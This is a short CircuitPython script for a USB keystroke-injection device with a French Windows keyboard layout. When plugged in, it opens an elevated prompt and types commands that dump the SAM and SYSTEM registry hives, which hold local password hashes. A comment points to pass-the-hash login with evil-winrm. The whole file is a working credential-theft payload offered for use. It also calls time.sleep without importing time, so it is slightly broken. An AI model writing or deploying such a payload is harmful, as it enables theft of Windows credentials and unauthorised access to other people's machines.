import usb_hid
from adafruit_hid.keyboard import Keyboard
from keyboard_layout_win_fr import KeyboardLayout
from keycode_win_fr import Keycode

#pass2hash with evil-winrm -i [IP] -u [user] -H [hash]

kdb = Keyboard(usb_hid.devices)
layout = KeyboardLayout(kdb)


time.sleep(2)

kdb.send(Keycode.WINDOWS, Keycode.MAJ, Keycode.ENTER)
time.sleep(2)
layout.write("reg save HKLM\sam ./sam.save\n")
kdb.send(Keycode.ENTER)
time.sleep(2)
layout.write("reg save HKLM\system ./system.save\n")
kdb.send(Keycode.ENTER)
#save the path with the username or just the username
